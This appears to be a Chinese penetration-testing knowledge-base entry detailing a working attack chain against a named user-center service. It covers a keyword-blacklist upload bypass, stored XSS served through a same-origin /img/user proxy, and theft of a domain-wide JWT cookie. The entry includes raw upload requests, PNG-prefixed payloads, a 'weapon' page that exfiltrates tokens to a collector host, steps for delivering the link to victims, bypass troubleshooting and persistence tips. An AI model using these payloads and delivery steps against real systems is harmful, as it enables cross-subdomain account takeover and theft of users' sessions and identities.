# AEGET/Tebbit 用户中心：上传关键字黑名单绕过 → /img/user 同源静态代理 → 存储型 XSS → 域级 token 窃取 → 跨子域账号接管

关联条目：原语（上传写 S3、扩展名决定 MIME）见本库 `aeget-uc-u-file-upload-s3-content-type-html`（id 495）。
该条当时结论是「HTML/SVG/PHP 正文件体被拦，未闭环到可执行 XSS」——本条目以实测推翻：**拦截是关键字黑名单，不是图片解码**，且应用侧存在 `/img/user/*` 同源代理，闭环成立。第二轮再加双账号实演与 Cookie 域范围取证，把影响面从「单账号会话窃取」抬到「跨子域全站账号接管」。

## 0. 结论速览

| 环节 | 结论 |
|---|---|
| 内容校验 | 只做字面量 `script` 黑名单匹配（`<script>` 被拒，`<img onerror>`/`<b>`/纯文本/PNG tEXt/JPEG COM/GIF comment 全放行） |
| 落地 | `https://<bucket>.s3.<region>.amazonaws.com/user/<ts+seq>.<ext>`，扩展名取 filename 最后一段，匿名可读 |
| 同源输出 | `GET https://<target>/img/user/<ts+seq>.html` → `200 text/html`，无 `CSP`、无 `X-Content-Type-Options` |
| 执行 | Chromium headless 渲染该 URL，`onerror` 内 JS 在应用源真实执行 |
| 会话位置 | 登录响应**无 Set-Cookie**，JWT 只在响应体里；前端 `setSharedCookie` 把它写进 `document.cookie` 的 `token`，属性 `domain=.linkdevnetwork.com; path=/; secure; SameSite=None` |
| 影响 | 同源 XSS 可读域级 token → 以受害者身份调 `/uc/u/user/infos` → 账号接管；因 Cookie 域覆盖整个 apex，**任一子域 XSS 都等价于全站账号接管** |
| 影响面 | 仅限存在 `/img/user/*` 直通的部署（dev/linkdev）；生产 aeget.com 该路径回落 SPA index，不可用 |

## 1. 前置条件

1. 有一个可用 JWT：同产品注册/登录链可绕过（注册不校验短信验证码、登录第二步不校验验证码，见本库 `aeget-uc-p-register-verifycode-geetest-bypass`、`aeget-uc-p-reset-second-no-phonecode-any-account-takeover`）。
2. 上传请求必须带齐平台头：`platform: web`、`version: 1.0.0`、`lang: en`、`tenantId: 3`、`asi-uuid: <uuid4>`、`Authorization: <JWT 原值，无 Bearer 前缀>`（带 `sign` 时用前端公钥对毫秒时间戳做 RSA_PKCS1v15 后 base64）。
3. 受害者已在目标 apex 下任一子域登录（token Cookie 存在浏览器里）。
4. 一个单向接收端（公网 HTTP/S 或同网可回连），用于收 XSS 外带的数据。浏览器端只要发得出去，不需要 CORS 响应。

## 2. 校验器性质测绘（关键，决定 payload 怎么写）

以 66 字节合法 1x1 PNG 为前缀，尾部追加不同片段，`Content-Type: image/png`、`filename: poc.html`：

| 尾部内容 | 结果 |
|---|---|
| `<script>alert(1)</script>` | 拒 `{"code":-1,"msg":"不支持的格式"}` |
| `<img src=/nope onerror="alert(1)">` | **通过**，落地 `.html` |
| `<b>hi</b>` | 通过 |
| 纯文本 | 通过 |
| PNG `tEXt` 块内嵌 HTML | 通过 |
| JPEG `COM` 段内嵌 HTML | 通过 |
| GIF comment 内嵌 HTML | 通过 |

→ 说明服务器**没有做图片解码/重编码**，只对请求字节做了一次 `script` 关键字匹配（`SCRIPT`/`ScRiPt` 之类大小写变体也要先跑一轮矩阵确认边界）。

## 3. 上传（原始请求）

```http
POST /uc/u/file/upload HTTP/1.1
Host: <target>
Authorization: <JWT>
platform: web
version: 1.0.0
lang: en
tenantId: 3
asi-uuid: <uuid4>
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="file"; filename="poc.html"
Content-Type: image/png

<66B 合法 1x1 PNG 字节><img src=/nope onerror="document.title='XSS_'+document.domain;document.body.innerHTML+='<p id=r>PWNED_'+document.domain+'</p>'">
--X--
```

响应：

```json
{"code":0,"msg":"success","data":"https://<bucket>.s3.<region>.amazonaws.com/user/2026110118203402629000056.html"}
```

PNG 头（十六进制，可直接当字节前缀）：

```
89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c489
0000000a49444154789c6300010000050001 0d0a2db4 0000000049454e44ae426082
```

## 4. 同源输出与执行验证

```bash
# 1) 匿名回读 S3 原件（确认字节没被改）
curl -s -o out.html -w '%{http_code} %{content_type} %{size_download}\n' '<S3 URL>'
sha256sum out.html

# 2) 走应用同源代理（关键：必须用应用域，S3 域跨源拿不到 Cookie）
curl -sI "https://<target>/img/user/<ts+seq>.html"
# 期望：HTTP/2 200 / content-type: text/html / 无 CSP、无 X-Content-Type-Options

# 3) 真实浏览器引擎执行验证
chromium --headless --dump-dom "https://<target>/img/user/<ts+seq>.html" \
  | grep -oE '<title>[^<]*</title>|<p id="r">[^<]*</p>'
# 实测输出：<title>XSS_aeget.linkdevnetwork.com</title>
#           <p id="r">PWNED_aeget.linkdevnetwork.com</p>
```

## 5. 会话位置：登录不下发 Cookie，token 只在响应体

```http
POST /uc/p/login/first HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

username=139****0001&telCountryCode=86&password=<RSA_PKCS1v15 密文>
```

```json
200 {"code":-10022,"msg":"<uuid>#139****0001_3"}
```

```http
POST /uc/p/login/second HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

prefixAuth=<uuid>%23139****0001_3
```

```json
200 {"code":0,"data":{"token":"eyJhbGciOiJSUzI1NiJ9..."}}   ← 响应头里没有 Set-Cookie
```

前端 `main.<hash>.chunk.js` 的 `setSharedCookie("token", e)` 负责落盘：

```
document.cookie = "token=<JWT>; path=/; domain=.linkdevnetwork.com; secure; SameSite=None"
```

判据与含义：响应体有 token、响应头无 `Set-Cookie` ⇒ 会话完全由前端 JS 写入 `document.cookie`。所以
- 只有「在浏览器里读 document.cookie」这一条窃取路线，攻击者拿不到别人的登录响应体；
- 任何同源 XSS 都等价于拿走完整 JWT（不是 CSRF token、不是短期票据）。

## 6. Cookie 域范围取证（决定影响面，必做）

Playwright 打开同一浏览器上下文，分别在 `a.<apex>` / `img.<apex>` / `www.<apex>` 读 `document.cookie`：

| 主机 | document.cookie 是否含 `token` |
|---|---|
| `a.<apex>` | 是 |
| `img.<apex>`（XSS 落点） | 是 |
| `www.<apex>` | 是 |
| 对照：`Set-Cookie: probe=1`（无 Domain、host-only） | 仅写它的主机可见 |

结论：token Cookie 的 `domain=<apex>`、`path=/`、`secure`、`SameSite=None`。因此
- **任一**子域上的 XSS（不限于 `/img/user`）都能读到同一 token → 全站所有子域账号接管；
- `secure` 要求页面是 https；http 子域读不到；
- 动手前先跑这张矩阵（浏览器实测，别从代码猜）：不同 apex 的白标/测试环境之间是否互通，全看这一行。

## 7. 会话窃取 → 账号接管

```js
// 读会话
var t = document.cookie.match(/(?:^|; )token=([^;]+)/)[1];
fetch('/uc/u/user/infos', {headers:{'Authorization': t}}).then(r=>r.text()).then(x=>console.log(x));
// 或外带
new Image().src = 'https://<collab>/c?d=' + encodeURIComponent(document.cookie);
```

拿到后离线复用：

```http
GET /uc/u/user/infos HTTP/1.1
Host: <target>
Authorization: <从 document.cookie 读到的 token>
```

实测回显（两轮不同账号）：

```json
{"code":0,"msg":"success","data":{"id":"3000270","tel":"139****0001", ...}}
{"code":0,"msg":"success","data":{"id":"3000275","tel":"139****0002", ...}}   ← 被窃者的完整身份
```

`code:0` + 受害者用户资料 = 认证接口认可该 Cookie 值，会话窃取成立。

## 8. 双账号端到端实演（A 上传，B 受害）

武器页 `payload_exfil2.html` = 66B PNG 魔数 +：

```html
<!doctype html><html><body>
<img src="/nope.png" onerror="
var m=document.cookie.match(/(?:^|; )token=([^;]+)/);var t=m?m[1]:'';
fetch('/uc/u/user/infos',{headers:{'Authorization':t}}).then(r=>r.text()).then(x=>{
  var f=document.createElement('form');f.method='POST';f.action='http://<collector>/collect';f.target='cf';
  var i=document.createElement('input');i.type='hidden';i.name='d';i.value='TOKEN='+t+'|INFO='+x;
  f.appendChild(i);document.body.appendChild(f);f.submit();
})">
</body></html>
```

为什么用表单 POST 而不是跨域 fetch：带 `Authorization` 的跨域 fetch 会触发预检，且无 ACAO 时读不到响应；表单 POST 是 simple request，单向发出即达，收集端不需要回 CORS 头。`f.target='cf'` 指向隐藏 iframe，避免整页跳走。

流程与判据：

1. A 登录 → `POST /uc/u/file/upload` → `200 {"code":0,...,"data":"https://<bucket>.s3.../user/<ts+seq>.html"}`；
2. `GET https://<target>/img/user/<ts+seq>.html` → `200 text/html`（实测 872B），无 `CSP`/`X-Content-Type-Options`，正文与上传一致；
3. B 的已登录浏览器打开该 URL → 页面 `title=XSS_<host>`，收集端收到
   `POST /collect` body：`d=DOMAIN%3D<host>%7CTOKEN%3DeyJhbGciOiJSUzI1NiJ9...%7CINFO%3D{"id":"3000275","tel":"139****0002",...}`；
4. 把窃得的 JWT 原样回放 `GET /uc/u/user/infos`（只带 `Authorization`，不带任何 Cookie）→ `200 {"code":0,...,"id":"3000275"}` ⇒ 攻击者获得 B 的身份与后续全部 API 权限。

## 9. 投递链

1. **setter 页**（可选，`.html`）：`document.cookie="token=<已知 JWT>; ..."` 仅用于自测；
2. **steal 页**（武器，`.html`）：按 §8 读 Cookie → 查身份 → 外带；
3. 真实投递把第 2 步的 `/img/user/...html` 链接给已登录用户（站内消息、客服会话、工单、外部 IM），点击即触发；
4. 同域其它 XSS 点（反射/存储/富文本）同样可复用 token 读取逻辑，不必再上传——影响面按 §6 判断。

## 10. 判据（四件套，缺一不算）

1. 上传 `code==0` 且 `data` 为 `https://<bucket>.s3.../user/<ts+seq>.html`；
2. `GET https://<target>/img/user/<ts+seq>.html` → `200` + `content-type: text/html` + 无 `CSP`/`X-Content-Type-Options`，body 与上传一致；
3. 浏览器引擎渲染该 URL 出现我们写入的 DOM 标记（`<title>`/注入节点）；
4. 页面里读到的 `token` 能作 `Authorization` 调 `/uc/u/user/infos` 返回该账号 `code:0` 资料；要做「接管」结论，必须有第 4 条 + 一个第二账号实演。

只有 1、2 不算 XSS；只有 3 不算接管（可能是我们自己写进去的 Cookie，§6 的 host-only 对照就是防这个）。

## 11. 失败原因对照

| 现象 | 原因 | 处置 |
|---|---|---|
| `{"code":-1,"msg":"不支持的格式"}` | 命中字面量 `script`（含 `<script src=...>`、`</script>`），或前缀不是合法图片魔数 | 换 `<img onerror>`/`<svg onload>`/`<body onload>`；确认前 8 字节是 `89504e47 0d0a1a0a` |
| 401 / 业务错误码 | 平台头缺失、`Authorization` 多了 `Bearer`、`sign` 时间戳偏差 | 按 §3 补齐；Authorization 用 JWT 原值 |
| S3 直链打开无反应 | 跨源，读不到 `.linkdevnetwork.com` 的 Cookie | 改用 `/img/user/<name>.html` |
| `/img/user/...` 返回 SPA index（生产 aeget.com 即如此） | 该部署没配静态直通 | 放弃该目标，只保留「S3 受信任域托管」价值 |
| `.html` 落地但代理回 `application/octet-stream` | 代理按对象元数据下发 | 试 `.svg`（`image/svg+xml` 同样可执行脚本）或 `a.jpg.html` 双扩展 |
| XSS 页在受害者端「没执行」但 DOM 正常 | 页面被当图片/下载处理，或响应带了 `nosniff` | 看响应头三件套（`content-type`/`CSP`/`nosniff`）；换扩展名或换代理路径 |
| 收集端收不到回连 | Chromium 新版本对公网页面访问回环地址实施 LocalNetworkAccessChecks；本次收集端在 127.0.0.1 | 加 `--disable-features=LocalNetworkAccessChecks`，或改用公网收集端 |
| 外带请求发不出或被拦 | 用了跨域 `fetch`/`XMLHttpRequest`（预检 + CORS）、或 `document.location` 跳走 | 用表单 POST / `Image().src` / `navigator.sendBeacon` 单向发 |
| Cookie 读不到 | token 不在 Cookie 而在 localStorage，或页面是 http 而 Cookie 带 `secure`，或跑在别的 apex | 先按 §6 打印 `document.cookie` 与 `location`，确认存储位置/协议/域 |

## 12. 边界与负面知识

- 校验是**黑名单关键字**，不是解码：绕过思路优先「换执行标签」而不是「伪造图片结构」（后者绕不过 `script` 本身时才有意义）。
- 已确认被拒：`PNG+<script>`。已确认放行：`PNG+纯文本`、`PNG+<b>hi</b>`、`PNG+<img onerror>`、`PNG tEXt`、`JPEG COM`、`GIF comment` → 目标若升级成解码校验，只剩元数据夹带值得继续试。
- 生产 aeget.com 的 `/img/user/*` 返回 7717B SPA index，未发现同源直通，影响面限定在 linkdev 部署；跨部署先打这一步再谈影响。
- 域级 Cookie 是双刃：它把单点 XSS 放大成全站接管，也意味着**任何一个子域的旧 XSS/子域接管**都能反打主站；反过来若两个环境不共享 apex，则互不影响——必须按 §6 实测，不能按代码猜。
- S3 对象匿名可读且长期有效，等于持久化水坑；清理时删对象或改 bucket 策略。
- 关联面（本条未逐项复验，按目标单独验证）：同源 XSS 后续可调 `/uc/u/apiUser/add` 一类账号/API 写接口做持久化；`/uc/u/google` 面据同任务报告会返回 TOTP secret，拿到后可长期维持二次验证入口。不要当成已证实结论使用。
